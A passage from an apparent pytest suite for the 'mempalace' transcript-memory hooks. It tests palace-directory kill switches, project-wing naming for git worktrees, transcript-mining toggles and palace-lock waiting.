    mock_ingest.assert_called_once_with(str(transcript.resolve()))
    mock_auto.assert_called_once()
    mock_sync.assert_not_called()


def test_session_end_checkpoint_visible_to_diary_read(
    monkeypatch, config, palace_path, kg, tmp_path
):
    """The SessionEnd in-process diary checkpoint is real and discoverable via
    diary_read (not mocked) — the diary half of #1341's clean-exit capture,
    mirroring test_stop_hook_checkpoint_visible_to_diary_read."""
    import chromadb

    from mempalace import mcp_server
    from mempalace.mcp_server import tool_diary_read

    monkeypatch.setattr(mcp_server, "_config", config)
    monkeypatch.setattr(mcp_server, "_get_kg", lambda *a, **kw: kg)
    client = chromadb.PersistentClient(path=palace_path)
    client.get_or_create_collection("mempalace_drawers", metadata={"hnsw:space": "cosine"})
    del client

    transcript = tmp_path / "session.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(5)],
    )

    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        spawned = {}

        def _fake_popen(cmd, **kwargs):
            spawned.setdefault("cmds", []).append(list(cmd))

            class _Proc:
                pid = os.getpid()

            return _Proc()

        # Mines stay detached. The diary child is recorded, then filed here
        # so the test does not wait on a second interpreter.
        with (
            patch("mempalace.hooks_cli._ingest_transcript"),
            patch("mempalace.hooks_cli._maybe_auto_ingest"),
            patch("mempalace.hooks_cli.subprocess.Popen", _fake_popen),
        ):
            hook_session_end(
                {"session_id": "sessX", "transcript_path": str(transcript)},
                "claude-code",
            )
    diary_cmds = [
        cmd for cmd in spawned.get("cmds", []) if "run_detached_diary_checkpoint" in " ".join(cmd)
    ]
    assert diary_cmds
    # The foreground left the mines to the child.
    assert len(spawned["cmds"]) == 1
    with (
        patch("mempalace.hooks_cli._ingest_transcript") as ingest,
        patch("mempalace.hooks_cli._maybe_auto_ingest"),
    ):
        hooks_cli_mod.run_detached_diary_checkpoint(diary_cmds[0][-1])
    ingest.assert_called_once_with(str(transcript))

    visible = tool_diary_read(agent_name="claude")
    assert visible.get("total", 0) >= 1
    assert "CHECKPOINT" in visible["entries"][0]["content"]


def test_hook_precompact_does_not_create_palace_dir_when_absent(tmp_path, monkeypatch):
    fake_root = _redirect_palace_root(monkeypatch, tmp_path)
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("")
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        hook_precompact(
            {"session_id": "absent", "transcript_path": str(transcript)},
            "claude-code",
        )
    assert json.loads(buf.getvalue() or "{}") == {}
    assert not fake_root.exists()


def test_hook_session_start_does_not_create_palace_dir_when_absent(tmp_path, monkeypatch):
    fake_root = _redirect_palace_root(monkeypatch, tmp_path)
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        hook_session_start({"session_id": "absent"}, "claude-code")
    assert json.loads(buf.getvalue() or "{}") == {}
    assert not fake_root.exists()


def test_log_does_not_create_palace_dir_when_absent(tmp_path, monkeypatch):
    fake_root = _redirect_palace_root(monkeypatch, tmp_path)
    _log("test message")
    assert not fake_root.exists()


def test_existing_dir_proceeds_normally(tmp_path, monkeypatch):
    """Regression: when PALACE_ROOT exists, hooks must proceed (no short-circuit)."""
    fake_root = tmp_path / "present-mempalace"
    fake_root.mkdir()
    monkeypatch.setattr(hooks_cli_mod, "PALACE_ROOT", fake_root)
    monkeypatch.setattr(hooks_cli_mod, "STATE_DIR", fake_root / "hook_state")
    monkeypatch.setattr(hooks_cli_mod, "_state_dir_initialized", False)
    _log("test message")
    # _log should have created the state dir under the existing palace root
    assert (fake_root / "hook_state").exists()
    assert (fake_root / "hook_state" / "hook.log").is_file()


def test_config_dir_satisfies_kill_switch_without_legacy_root(tmp_path, monkeypatch):
    """A fresh install since #148 has its config dir but no ~/.mempalace.

    Before the fix every hook short-circuited on such an install, so a fresh
    ``mempalace init`` followed by a PreCompact hook filed nothing.
    """
    fake_root = _redirect_palace_root(monkeypatch, tmp_path)
    config_root = tmp_path / "xdg" / "mempalace"
    config_root.mkdir(parents=True)
    monkeypatch.setattr(hooks_cli_mod, "_config_root", lambda: config_root)

    assert hooks_cli_mod._palace_root_exists() is True
    _log("test message")
    assert (fake_root / "hook_state" / "hook.log").is_file()


def test_kill_switch_config_root_follows_config_resolution(tmp_path, monkeypatch):
    """``_config_root`` resolves the way ``mempalace.config`` does."""
    config_dir = tmp_path / "explicit-config"
    config_dir.mkdir()
    monkeypatch.setenv("MEMPALACE_CONFIG_DIR", str(config_dir))

    assert hooks_cli_mod._config_root() == config_dir


def test_regular_file_at_palace_root_treated_as_absent(tmp_path, monkeypatch):
    """A regular file at ~/.mempalace must be treated the same as absent.

    ``Path.exists()`` returns True for a regular file, which would let the
    kill-switch be bypassed and crash later when ``STATE_DIR.mkdir()`` runs
    on ``NotADirectoryError``. ``_palace_root_exists()`` must use
    ``is_dir()`` so a stray file (or broken symlink) short-circuits cleanly.
    """
    fake_root = tmp_path / "file-not-dir"
    fake_root.write_text("oops, this is a file not a directory")
    monkeypatch.setattr(hooks_cli_mod, "PALACE_ROOT", fake_root)
    monkeypatch.setattr(hooks_cli_mod, "_config_root", lambda: tmp_path / "absent-config")
    monkeypatch.setattr(hooks_cli_mod, "STATE_DIR", fake_root / "hook_state")
    monkeypatch.setattr(hooks_cli_mod, "_state_dir_initialized", False)

    # _palace_root_exists() is the source of truth — it must return False.
    assert hooks_cli_mod._palace_root_exists() is False

    # Hooks must short-circuit (return {} on stdout) and not touch disk.
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        hook_session_start({"session_id": "file-at-root"}, "claude-code")
    assert json.loads(buf.getvalue() or "{}") == {}

    # _log must also short-circuit — it must NOT try to mkdir a path under a
    # regular file (which would raise NotADirectoryError).
    _log("test message")  # would raise if not short-circuited

    # The stray file is left untouched; we never try to convert it.
    assert fake_root.is_file()
    assert fake_root.read_text() == "oops, this is a file not a directory"


# --- _project_wing: hook-ingested transcripts file under the project wing ---


def _write_transcript_with_cwd(tmp_path, cwd, name="s.jsonl"):
    path = tmp_path / ".claude" / "projects" / "-Users-me-dev-thing" / name
    path.parent.mkdir(parents=True, exist_ok=True)
    lines = [
        json.dumps({"type": "queue-operation"}),
        json.dumps({"type": "user", "cwd": cwd, "message": {"content": "hi"}}),
    ]
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return str(path)


def test_project_wing_uses_the_project_from_cwd(tmp_path):
    from mempalace.hooks_cli import _project_wing

    path = _write_transcript_with_cwd(tmp_path, "/Users/me/dev/mempalace")
    assert _project_wing(path) == "mempalace"


def test_project_wing_collapses_worktrees_and_hyphens(tmp_path):
    from mempalace.hooks_cli import _project_wing

    path = _write_transcript_with_cwd(tmp_path, "/Users/me/dev/acme-app/.claude/worktrees/x")
    assert _project_wing(path) == "acme_app"


def test_project_wing_home_directory_sessions_go_to_the_workstation(tmp_path, monkeypatch):
    from mempalace import hooks_cli

    monkeypatch.setattr(hooks_cli.Path, "home", classmethod(lambda cls: Path("/Users/me")))
    path = _write_transcript_with_cwd(tmp_path, "/Users/me/")
    monkeypatch.setattr(hooks_cli.sys, "platform", "darwin")
    assert hooks_cli._project_wing(path) == "mac_workstation"
    monkeypatch.setattr(hooks_cli.sys, "platform", "win32")
    assert hooks_cli._project_wing(path) == "windows_workstation"
    monkeypatch.setattr(hooks_cli.sys, "platform", "linux")
    assert hooks_cli._project_wing(path) == "linux_workstation"


def test_project_wing_falls_back_to_the_encoded_folder_then_sessions(tmp_path):
    from mempalace.hooks_cli import _project_wing

    path = tmp_path / ".claude" / "projects" / "-Users-me-dev-thing" / "no-cwd.jsonl"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps({"type": "queue-operation"}) + "\n", encoding="utf-8")
    assert _project_wing(str(path)) == "thing"
    assert _project_wing("/some/random/path.jsonl") == "sessions"


def test_ingest_transcript_passes_the_project_wing_to_mine(tmp_path, monkeypatch):
    from mempalace import hooks_cli

    path = _write_transcript_with_cwd(tmp_path, "/Users/me/dev/mempalace")
    Path(path).write_text(Path(path).read_text() + "x" * 200, encoding="utf-8")
    monkeypatch.setattr(hooks_cli, "_validate_transcript_path", lambda p: Path(p))
    monkeypatch.setattr(hooks_cli, "MempalaceConfig", lambda: MagicMock(hooks_mine_transcript=True))

    class Routing:
        blocked = False
        use_daemon = False

    monkeypatch.setattr(hooks_cli, "_current_hook_write_routing", lambda: Routing())
    spawned = []
    monkeypatch.setattr(hooks_cli, "_spawn_mine", lambda cmd: spawned.append(cmd))
    hooks_cli._ingest_transcript(path)
    assert spawned and spawned[0][-2:] == ["--wing", "mempalace"]

    Routing.use_daemon = True
    jobs = []
    monkeypatch.setattr(
        hooks_cli, "_submit_daemon_job", lambda kind, payload, **kw: jobs.append(payload)
    )
    hooks_cli._ingest_transcript(path)
    assert jobs and jobs[0]["wing"] == "mempalace"


# --- hooks.mine_transcript toggle (#2403 defect 3) ---


def test_ingest_transcript_skipped_when_mine_transcript_false(tmp_path):
    """The raw transcript mine has its own switch, independent of auto_save."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen,
    ):
        mock_cfg_cls.return_value.hooks_mine_transcript = False
        # Nothing is in flight, so a failed diary beside it still retries.
        assert hooks_cli_mod._ingest_transcript(str(transcript)) is False
    mock_popen.assert_not_called()


def test_ingest_transcript_runs_when_mine_transcript_true(tmp_path):
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"),
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen,
    ):
        mock_cfg_cls.return_value.hooks_mine_transcript = True
        hooks_cli_mod._ingest_transcript(str(transcript))
    assert mock_popen.called


def test_stop_hook_checkpoints_without_mining(tmp_path):
    """auto_save on + mine_transcript off = checkpoint filed, nothing mined."""
    data = _stop_data(tmp_path)
    save_result = {"drawers_filed": 1, "messages_folded": 4, "themes": []}
    with (
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result) as mock_save,
        patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen,
    ):
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_silent_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        mock_cfg_cls.return_value.hooks_mine_transcript = False
        result = _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    mock_save.assert_called_once()
    mock_popen.assert_not_called()
    assert "1 checkpoint saved" in result["systemMessage"]


def test_precompact_checkpoints_when_mining_disabled(tmp_path):
    """Compaction still captures something when the transcript mine is off."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(5)],
    )
    with (
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
        patch(
            "mempalace.hooks_cli._save_diary_direct",
            return_value={"drawers_filed": 0, "messages_folded": 5},
        ) as mock_save,
        patch("mempalace.hooks_cli._mine_sync"),
    ):
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hooks_mine_transcript = False
        mock_cfg_cls.return_value.hook_desktop_toast = False
        _capture_hook_output(
            hook_precompact,
            {"session_id": "test", "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    mock_ingest.assert_not_called()
    mock_save.assert_called_once()
    # Compaction must not wait on a busy daemon for the checkpoint.
    assert mock_save.call_args.kwargs["wait"] is False


@pytest.mark.parametrize("queued", [True, False])
def test_precompact_leaves_the_project_mine_to_a_queued_checkpoint(tmp_path, queued):
    """A mine started beside the queued child would hold the lock its diary needs."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hi"}}])
    with (
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli._save_diary_direct", return_value={"checkpoint_queued": queued}),
        patch("mempalace.hooks_cli._mine_sync") as mock_mine,
    ):
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hooks_mine_transcript = False
        mock_cfg_cls.return_value.hook_desktop_toast = False
        _capture_hook_output(
            hook_precompact,
            {"session_id": "test", "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    assert mock_mine.called is not queued


def test_flush_checkpoint_is_queued_beside_a_running_stop_checkpoint(tmp_path):
    """No later Stop retries a PreCompact or SessionEnd flush, so it is not skipped."""
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"),
        patch("mempalace.hooks_cli.subprocess.Popen") as popen,
    ):
        popen.return_value.pid = os.getpid()  # a live child holds each slot
        queue = hooks_cli_mod._queue_diary_checkpoint
        assert queue({"session_id": "s", "entry": "stop", "exchange_count": 15}) is True
        assert queue({"session_id": "s", "entry": "stop", "exchange_count": 16}) is False
        assert queue({"session_id": "s", "entry": "flush", "exchange_count": None}) is True
    entries = {json.loads(p.read_text())["entry"] for p in tmp_path.glob("diary_checkpoint_*")}
    assert entries == {"stop", "flush"}


def test_precompact_checkpoint_rejects_unvalidated_transcript_path(tmp_path):
    """The checkpoint branch must apply the same path validation as the mine."""
    notes = tmp_path / "notes.txt"
    _write_transcript(notes, [{"message": {"role": "user", "content": "secret"}}])
    with (
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli._save_diary_direct") as mock_save,
        patch("mempalace.hooks_cli._mine_sync"),
    ):
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hooks_mine_transcript = False
        mock_cfg_cls.return_value.hook_desktop_toast = False
        _capture_hook_output(
            hook_precompact,
            {"session_id": "test", "transcript_path": str(notes)},
            state_dir=tmp_path,
        )
    mock_save.assert_not_called()


def test_save_diary_direct_without_wait_does_not_block_on_daemon(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hello there"}}])

    class Routing:
        blocked = False
        use_daemon = True

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._current_hook_write_routing", return_value=Routing()),
        patch("mempalace.hooks_cli._submit_daemon_job") as submit,
    ):
        result = hooks_cli_mod._save_diary_direct(
            str(transcript), "s", agent_name="claude", wait=False
        )
    assert submit.call_args.kwargs["wait"] is False
    assert result["drawers_filed"] == 0


def test_precompact_mines_transcript_by_default(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hi"}}])
    with (
        patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls,
        patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
        patch("mempalace.hooks_cli._save_diary_direct") as mock_save,
        patch("mempalace.hooks_cli._mine_sync"),
    ):
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hooks_mine_transcript = True
        _capture_hook_output(
            hook_precompact,
            {"session_id": "test", "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    mock_ingest.assert_called_once()
    mock_save.assert_not_called()


# --- _project_wing: linked git worktrees file under the main checkout ---


def _make_main_repo(root):
    """A normal checkout at ``root`` with a ``.git`` directory."""
    (root / ".git" / "worktrees").mkdir(parents=True)
    return root / ".git"


def _add_linked_worktree(common_dir, wt_dir, name, relative=False, backslashes=False):
    """A linked worktree at ``wt_dir`` whose ``.git`` file points into ``common_dir``.

    Mirrors what ``git worktree add`` writes: ``<wt>/.git`` holds
    ``gitdir: <common>/worktrees/<name>``, and that gitdir holds a
    ``commondir`` file pointing back at the common dir (``../..``).
    """
    gitdir = common_dir / "worktrees" / name
    gitdir.mkdir(parents=True)
    (gitdir / "commondir").write_text("../..\n", encoding="utf-8")
    wt_dir.mkdir(parents=True, exist_ok=True)
    target = os.path.relpath(gitdir, wt_dir) if relative else str(gitdir)
    if backslashes:
        target = target.replace("/", "\\")
    (wt_dir / ".git").write_text(f"gitdir: {target}\n", encoding="utf-8")
    return wt_dir


def test_project_wing_external_worktree_files_under_the_main_checkout(tmp_path):
    # T3 Code / Conductor style: worktrees live outside the project.
    from mempalace.hooks_cli import _project_wing

    common = _make_main_repo(tmp_path / "dev" / "acme-app")
    wt = _add_linked_worktree(
        common, tmp_path / "t3" / "worktrees" / "acme-app" / "t3-1a2b3c", "t3"
    )
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    assert _project_wing(path) == "acme_app"


def test_project_wing_same_branch_name_in_two_repos_stays_apart(tmp_path):
    # Herdr style: <root>/<repo>/<branch>, where the leaf is a branch name.
    from mempalace.hooks_cli import _project_wing

    for repo in ("alpha", "beta"):
        common = _make_main_repo(tmp_path / "src" / repo)
        _add_linked_worktree(common, tmp_path / "herdr" / repo / "dev", "dev")
    alpha = _write_transcript_with_cwd(
        tmp_path, str(tmp_path / "herdr" / "alpha" / "dev"), "a.jsonl"
    )
    beta = _write_transcript_with_cwd(tmp_path, str(tmp_path / "herdr" / "beta" / "dev"), "b.jsonl")
    assert _project_wing(alpha) == "alpha"
    assert _project_wing(beta) == "beta"


def test_project_wing_sibling_worktree_files_under_the_repo(tmp_path):
    # Plain `git worktree add ../<repo>-<branch>`, with a relative gitdir.
    from mempalace.hooks_cli import _project_wing

    common = _make_main_repo(tmp_path / "repo")
    wt = _add_linked_worktree(common, tmp_path / "repo-feature", "repo-feature", relative=True)
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    assert _project_wing(path) == "repo"


def test_project_wing_subdirectory_of_a_worktree_files_under_the_repo(tmp_path):
    from mempalace.hooks_cli import _project_wing

    common = _make_main_repo(tmp_path / "repo")
    wt = _add_linked_worktree(common, tmp_path / "wts" / "wt1", "wt1")
    sub = wt / "packages" / "api"
    sub.mkdir(parents=True)
    path = _write_transcript_with_cwd(tmp_path, str(sub))
    assert _project_wing(path) == "repo"


def test_project_wing_worktree_of_a_bare_repo_drops_the_git_suffix(tmp_path):
    from mempalace.hooks_cli import _project_wing

    common = tmp_path / "repos" / "my-app.git"
    (common / "worktrees").mkdir(parents=True)
    wt = _add_linked_worktree(common, tmp_path / "wts" / "main", "main")
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    assert _project_wing(path) == "my_app"


def test_project_wing_bare_repo_in_a_dot_folder_uses_the_enclosing_project(tmp_path):
    # "<proj>/.bare" holds the bare repo, "<proj>/.git" points at it, and the
    # worktrees sit beside it: the project is <proj>, not ".bare".
    from mempalace.hooks_cli import _project_wing

    proj = tmp_path / "code" / "acme-app"
    common = proj / ".bare"
    (common / "worktrees").mkdir(parents=True)
    (proj / ".git").write_text("gitdir: ./.bare\n", encoding="utf-8")
    wt = _add_linked_worktree(common, proj / "feature-x", "feature-x", relative=True)
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    assert _project_wing(path) == "acme_app"


def test_project_wing_windows_style_paths_in_a_worktree(tmp_path):
    # Backslashes in both the recorded cwd and the gitdir pointer.
    from mempalace.hooks_cli import _project_wing

    common = _make_main_repo(tmp_path / "repo")
    wt = _add_linked_worktree(
        common, tmp_path / "wts" / "wt1", "wt1", relative=True, backslashes=True
    )
    path = _write_transcript_with_cwd(tmp_path, str(wt).replace("/", "\\"))
    assert _project_wing(path) == "repo"


def test_project_wing_codex_rollout_in_a_worktree(tmp_path):
    from mempalace.hooks_cli import _project_wing

    common = _make_main_repo(tmp_path / "repo")
    wt = _add_linked_worktree(common, tmp_path / "wts" / "wt1", "wt1")
    path = tmp_path / "rollout.jsonl"
    meta = {"type": "session_meta", "payload": {"cwd": str(wt)}}
    path.write_text(json.dumps(meta) + "\n", encoding="utf-8")
    assert _project_wing(str(path)) == "repo"


def test_project_wing_normal_checkout_and_its_subdirectory_are_unchanged(tmp_path):
    # Wing stability (#2057): only linked worktrees change behaviour.
    from mempalace.hooks_cli import _project_wing

    repo = tmp_path / "acme-app"
    _make_main_repo(repo)
    sub = repo / "packages" / "api"
    sub.mkdir(parents=True)
    assert _project_wing(_write_transcript_with_cwd(tmp_path, str(repo), "a.jsonl")) == "acme_app"
    assert _project_wing(_write_transcript_with_cwd(tmp_path, str(sub), "b.jsonl")) == "api"


def test_project_wing_non_git_and_deleted_folders_keep_the_leaf(tmp_path):
    from mempalace.hooks_cli import _project_wing

    notes = tmp_path / "notes"
    notes.mkdir()
    gone = tmp_path / "t3" / "worktrees" / "acme-app" / "t3-gone"
    assert _project_wing(_write_transcript_with_cwd(tmp_path, str(notes), "a.jsonl")) == "notes"
    assert _project_wing(_write_transcript_with_cwd(tmp_path, str(gone), "b.jsonl")) == "t3_gone"


def test_project_wing_deleted_in_project_worktree_still_collapses(tmp_path):
    # The marker-based collapse stays as the fallback once the folder is gone.
    from mempalace.hooks_cli import _project_wing

    repo = tmp_path / "acme-app"
    _make_main_repo(repo)
    gone = repo / ".claude" / "worktrees" / "gone"
    assert _project_wing(_write_transcript_with_cwd(tmp_path, str(gone))) == "acme_app"


@pytest.mark.parametrize(
    "setup",
    ["garbage", "missing_gitdir", "missing_commondir", "binary"],
)
def test_project_wing_broken_worktree_pointers_fall_back(tmp_path, setup):
    from mempalace.hooks_cli import _project_wing

    wt = tmp_path / "wts" / "wt-leaf"
    wt.mkdir(parents=True)
    common = _make_main_repo(tmp_path / "repo")
    if setup == "garbage":
        (wt / ".git").write_text("this is not a git pointer\n", encoding="utf-8")
    elif setup == "missing_gitdir":
        (wt / ".git").write_text(f"gitdir: {tmp_path / 'nowhere'}\n", encoding="utf-8")
    elif setup == "missing_commondir":
        # A submodule-style pointer: a gitdir with no commondir file.
        gitdir = common / "modules" / "sub"
        gitdir.mkdir(parents=True)
        (wt / ".git").write_text(f"gitdir: {gitdir}\n", encoding="utf-8")
    else:
        (wt / ".git").write_bytes(b"\xff\xfe\x00gitdir: \x00\x80")
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    assert _project_wing(path) == "wt_leaf"


def test_project_wing_home_directory_wins_even_inside_a_worktree(tmp_path, monkeypatch):
    from mempalace import hooks_cli

    common = _make_main_repo(tmp_path / "dotfiles")
    home = _add_linked_worktree(common, tmp_path / "home" / "me", "me")
    monkeypatch.setattr(hooks_cli.Path, "home", classmethod(lambda cls: home))
    monkeypatch.setattr(hooks_cli.sys, "platform", "linux")
    path = _write_transcript_with_cwd(tmp_path, str(home))
    assert hooks_cli._project_wing(path) == "linux_workstation"


def test_ingest_transcript_files_a_worktree_session_under_the_main_project(tmp_path, monkeypatch):
    # The diary checkpoint and the ingest share _project_wing; check ingest end to end.
    from mempalace import hooks_cli

    common = _make_main_repo(tmp_path / "acme-app")
    wt = _add_linked_worktree(common, tmp_path / "t3" / "acme-app" / "t3-9f8e", "t3-9f8e")
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    Path(path).write_text(Path(path).read_text() + "x" * 200, encoding="utf-8")
    monkeypatch.setattr(hooks_cli, "_validate_transcript_path", lambda p: Path(p))
    monkeypatch.setattr(hooks_cli, "MempalaceConfig", lambda: MagicMock(hooks_mine_transcript=True))

    class Routing:
        blocked = False
        use_daemon = False

    monkeypatch.setattr(hooks_cli, "_current_hook_write_routing", lambda: Routing())
    spawned = []
    monkeypatch.setattr(hooks_cli, "_spawn_mine", lambda cmd: spawned.append(cmd))
    hooks_cli._ingest_transcript(path)
    assert spawned and spawned[0][-2:] == ["--wing", "acme_app"]


@pytest.mark.skipif(shutil.which("git") is None, reason="git not installed")
def test_project_wing_real_git_worktree(tmp_path):
    from mempalace.hooks_cli import _project_wing

    repo = tmp_path / "real-repo"
    repo.mkdir()
    env = {
        **os.environ,
        "GIT_AUTHOR_NAME": "t",
        "GIT_AUTHOR_EMAIL": "t@example.com",
        "GIT_COMMITTER_NAME": "t",
        "GIT_COMMITTER_EMAIL": "t@example.com",
    }

    def git(*args):
        subprocess.run(
            ["git", "-c", "commit.gpgsign=false", *args],
            cwd=repo,
            env=env,
            check=True,
            capture_output=True,
        )

    git("init", "-q")
    git("commit", "-q", "--allow-empty", "-m", "init")
    wt = tmp_path / "elsewhere" / "feature-x"
    git("worktree", "add", "-q", "-b", "feature-x", str(wt))
    path = _write_transcript_with_cwd(tmp_path, str(wt))
    assert _project_wing(path) == "real_repo"


# --- #3124: a hook ingest that loses the palace lock ---


def _refusing_palace_lock(refusals, holder_pid=4242):
    """Stand-in for ``mine_palace_lock`` that refuses ``refusals`` times."""
    from mempalace.palace import MineAlreadyRunning

    state = {"left": refusals, "calls": 0, "held": False}

    @contextlib.contextmanager
    def _lock(palace_path):
        state["calls"] += 1
        if state["left"] > 0:
            state["left"] -= 1
            raise MineAlreadyRunning("palace is held by PID", holder_pid=holder_pid)
        state["held"] = True
        try:
            yield
        finally:
            state["held"] = False

    return _lock, state


def _hook_log(tmp_path) -> str:
    return (tmp_path / ".mempalace" / "hook_state" / "hook.log").read_text()


def test_hook_mine_waits_for_a_held_palace_lock(tmp_path, monkeypatch):
    lock, state = _refusing_palace_lock(2)
    sleeps = []
    monkeypatch.setenv("MEMPALACE_MINE_PID_FILE", str(tmp_path / "slot.pid"))
    monkeypatch.setattr("mempalace.palace.mine_palace_lock", lock)
    monkeypatch.setattr(hooks_cli_mod.time, "sleep", sleeps.append)

    with contextlib.ExitStack() as stack:
        hooks_cli_mod.hold_palace_lock_for_hook_mine(
            stack, str(tmp_path / "palace"), str(tmp_path / "sess-a.jsonl"), "convos"
        )
        assert state["held"] is True
    assert state["held"] is False
    assert state["calls"] == 3
    assert sleeps == [1.0, 2.0]
    log = _hook_log(tmp_path)
    assert (
        "Transcript ingest waiting for the palace lock (lock held by PID 4242): sess-a.jsonl" in log
    )
    assert "Transcript ingest got the palace lock after" in log
    assert "refused" not in log


def test_hook_mine_refusal_is_timestamped_and_names_the_transcript(tmp_path, monkeypatch):
    import re

    from mempalace.palace import MineAlreadyRunning

    lock, state = _refusing_palace_lock(99)
    monkeypatch.setenv("MEMPALACE_MINE_PID_FILE", str(tmp_path / "slot.pid"))
    monkeypatch.setenv("MEMPALACE_HOOK_MINE_LOCK_WAIT_SECONDS", "0")
    monkeypatch.setattr("mempalace.palace.mine_palace_lock", lock)
    monkeypatch.setattr(
        hooks_cli_mod.time, "sleep", lambda s: pytest.fail("a zero wait must not sleep")
    )

    with contextlib.ExitStack() as stack, pytest.raises(MineAlreadyRunning):
        hooks_cli_mod.hold_palace_lock_for_hook_mine(
            stack, str(tmp_path / "palace"), str(tmp_path / "sess-a.jsonl"), "convos"
        )
    assert state["calls"] == 1
    assert re.search(
        r"^\[\d\d:\d\d:\d\d\] Transcript ingest refused "
        r"\(lock held by PID 4242, waited 0s\): sess-a\.jsonl$",
        _hook_log(tmp_path),
        re.MULTILINE,
    )


def test_hook_mine_wait_is_bounded(tmp_path, monkeypatch):
    from mempalace.palace import MineAlreadyRunning

    lock, state = _refusing_palace_lock(10_000)
    clock = {"now": 1000.0}
    monkeypatch.setenv("MEMPALACE_MINE_PID_FILE", str(tmp_path / "slot.pid"))
    monkeypatch.delenv("MEMPALACE_HOOK_MINE_LOCK_WAIT_SECONDS", raising=False)
    monkeypatch.setattr("mempalace.palace.mine_palace_lock", lock)
    monkeypatch.setattr(hooks_cli_mod.time, "monotonic", lambda: clock["now"])
    monkeypatch.setattr(
        hooks_cli_mod.time, "sleep", lambda s: clock.__setitem__("now", clock["now"] + s)
    )

    with contextlib.ExitStack() as stack, pytest.raises(MineAlreadyRunning):
        hooks_cli_mod.hold_palace_lock_for_hook_mine(
            stack, str(tmp_path / "palace"), str(tmp_path / "sess-a.jsonl"), "convos"
        )
    assert clock["now"] - 1000.0 == hooks_cli_mod._MINE_LOCK_WAIT_DEFAULT
    assert state["calls"] < 40
    assert "Transcript ingest refused (lock held by PID 4242, waited 300s): sess-a.jsonl" in (
        _hook_log(tmp_path)
    )


def test_manual_mine_does_not_wait_for_the_palace_lock(tmp_path, monkeypatch):
    lock, state = _refusing_palace_lock(99)
    monkeypatch.delenv("MEMPALACE_MINE_PID_FILE", raising=False)
    monkeypatch.setattr("mempalace.palace.mine_palace_lock", lock)

    with contextlib.ExitStack() as stack:
        hooks_cli_mod.hold_palace_lock_for_hook_mine(
            stack, str(tmp_path / "palace"), str(tmp_path / "sess-a.jsonl"), "convos"
        )
    assert state["calls"] == 0


def test_cmd_mine_from_a_hook_logs_the_refusal_and_exits_nonzero(tmp_path, monkeypatch):
    import argparse

    from mempalace.cli import cmd_mine

    lock, _state = _refusing_palace_lock(99)
    monkeypatch.setenv("MEMPALACE_MINE_PID_FILE", str(tmp_path / "slot.pid"))
    monkeypatch.setenv("MEMPALACE_HOOK_MINE_LOCK_WAIT_SECONDS", "0")
    monkeypatch.setattr("mempalace.palace.mine_palace_lock", lock)
    routing = MagicMock(use_daemon=False)
    args = argparse.Namespace(
        dir=str(tmp_path / "sess-b.jsonl"),
        palace=str(tmp_path / "palace"),
        mode="convos",
        wing="w",
        agent="mempalace",
        limit=0,
        dry_run=False,
        no_gitignore=False,
        include_ignored=[],
        extract="exchange",
        include_subagents=False,
    )
    with (
        patch("mempalace.cli._resolve_cli_write_routing_or_exit", return_value=routing),
        patch("mempalace.cli._exit_on_misspelled_embedding_model"),
        patch("mempalace.cli._forward_mine_to_hub", return_value=False),
